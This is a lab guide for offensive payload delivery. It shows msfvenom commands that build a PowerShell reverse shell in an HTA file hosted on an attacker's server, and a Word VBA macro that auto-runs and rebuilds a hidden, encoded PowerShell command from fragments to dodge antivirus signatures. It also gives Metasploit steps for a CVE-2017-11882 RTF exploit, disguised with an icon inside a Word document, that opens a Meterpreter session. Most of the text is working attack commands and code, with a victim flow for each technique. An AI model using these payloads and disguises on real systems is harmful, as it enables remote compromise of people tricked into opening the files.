# Payload Generation & HTA Delivery — Lab Guide

> **Purpose:** Generate payloads, deliver them via HTA or Word macros, and establish a reverse shell in an authorized lab environment.

---

## Part 1 — HTA Payload Delivery

**HTA** is a Windows HTML Application executed by `mshta.exe` (not the browser), running with full user privileges — no browser sandbox. Supported scripts: VBScript, JScript, PowerShell. Available on Windows 10/11.

**Generate the payload:**
```bash
sudo msfvenom -p windows/shell_reverse_tcp \
LHOST=<attacker-ip> \
LPORT=<attacker-listener-port> \
-f hta-psh \
-o /var/www/html/file.hta
```

| Option | Description |
|--------|-------------|
| `-p windows/shell_reverse_tcp` | Windows Reverse TCP shell payload |
| `LHOST` | Attacker's callback IP |
| `LPORT` | Attacker's listening port |
| `-f hta-psh` | HTA output with embedded PowerShell |
| `-o /var/www/html/file.hta` | Save to web server root |

**Hosting:** The file is accessible at `http://<attacker-ip>/file.hta`.

**Victim flow:** Clicks link → downloads/opens HTA → allows execution → `mshta.exe` runs → embedded PowerShell connects back → reverse shell established.

**Why it still works:** Internet Explorer is retired, but `mshta.exe` and the MSHTML (Trident) engine remain in modern Windows. The browser only downloads the file; execution is done by `mshta.exe`. Campaigns like DRILLAPP confirm HTA execution is still viable.

**Microsoft Edge as delivery — why it matters (brief):**

Modern Microsoft Edge can still deliver HTA files because the execution chain doesn't depend on the browser — it only downloads/launches the file, and mshta.exe + the MSHTML (Trident) engine (still shipped with Windows) do the actual execution. That's why HTA-based attacks remain viable even after Internet Explorer's retirement.

---

## Part 2 — Payload Splitting & Word Macro Execution

**Concept:** Instead of one long PowerShell command (easy for AV/EDR to signature), split it into ~50-character chunks stored as separate VBA strings. The macro concatenates them at runtime.

**Splitting example:**
```python
payload = "powershell.exe -nop -w hidden -e aQBlAHgAKABpAHcAcgAgAGgAdAB0AHAA..."
n = 50
for i in range(0, len(payload), n):
    print('Str = Str + "' + payload[i:i+n] + '"')
```

**Macro structure:**
```vba
Sub AutoOpen()
    test1
End Sub

Sub Document_Open()
    test1
End Sub

Sub test1()
    Dim Str As String
    Str = ""
    Str = Str + "powershell.exe -nop -w hidden -e "
    Str = Str + "EMAVQBhAGcAQBqAE4ANgA4ADQAMQBxAE0AdAA3..."
    Str = Str + "AyWb+RAHQAYgBDAFUAQbDAFUAZABZAGgANgBc..."
    ' Additional fragments...
    CreateObject("Wscript.Shell").Run Str
End Sub
```

| Component | Purpose |
|-----------|---------|
| `AutoOpen` / `Document_Open` | Auto-run when document opens (if macros enabled) |
| `test1()` | Builds the full PowerShell command |
| `Str = Str + "..."` | Appends each fragment |
| `CreateObject("Wscript.Shell").Run Str` | Executes the reconstructed command |

| Parameter | Description |
|-----------|-------------|
| `-w hidden` | Hidden PowerShell window |
| `-e` | Base64-encoded content |

**Victim flow:** Opens `.docm`/`.doc` → security warning → clicks **Enable Content** → macro runs → fragments joined → PowerShell executes hidden → reverse shell connects back.

**Notes:**
- **Protected View** blocks macro execution until user enables editing.
- **Group Policy** often disables macros entirely.
- Requires **user interaction** — not a software vulnerability exploit.
- Splitting reduces simple signature matching but does **not** guarantee AV/EDR bypass; behavior analysis still detects it.

---

## Part 3 — RTF Payload & Word Embedding (CVE-2017-11882)

**Concept:** Generate an RTF exploiting the Office Equation Editor buffer overflow, embed it in a Word document as a disguised OLE icon. Clicking the icon triggers the exploit — **no macros required**.

**Generate the RTF:**
```bash
msfconsole

use exploit/windows/fileformat/office_ms17_11882

set PAYLOAD windows/meterpreter/reverse_tcp
set LHOST <your-ip>
set LPORT <your-port>
set FILENAME invoice.rtf

run
```

**What it does:**
- Exploits **CVE-2017-11882**, a buffer overflow in Microsoft Office Equation Editor.
- Targets Office 2007, 2010, 2013, 2016.
- Produces `invoice.rtf` containing a malicious OLE object.

**Embed & disguise:**
1. New Word document → **Insert → Object**
2. **Create from File** → select `invoice.rtf`
3. Enable **Display as icon** → OK
4. Right-click icon → **Change Icon** → pick a familiar icon (PDF/Word/Image)

**Victim flow:** Opens document → clicks embedded icon → RTF loads → Equation Editor processes it → buffer overflow → payload executes → Meterpreter session.

**Part 2 vs Part 3:**

| Part 2 (VBA Macro) | Part 3 (CVE-2017-11882) |
|--------------------|-------------------------|
| Requires Office macros | No macros required |
| User must enable macros | Exploits a software vulnerability |
| Uses VBA code | Uses Equation Editor vulnerability |
| Macro warning visible | May go unnoticed |

---

## Key Takeaways

- HTA runs via `mshta.exe` with current user privileges — still supported on modern Windows.
- `msfvenom` generates HTA payloads wrapping PowerShell reverse shells.
- Payload splitting hides long commands from simple signatures but not from behavior analysis.
- VBA macros need user-enabled macros; Protected View and Group Policy can block them.
- CVE-2017-11882 needs no macros — it exploits the Equation Editor via embedded RTF.
- All techniques require the victim to interact with the file.
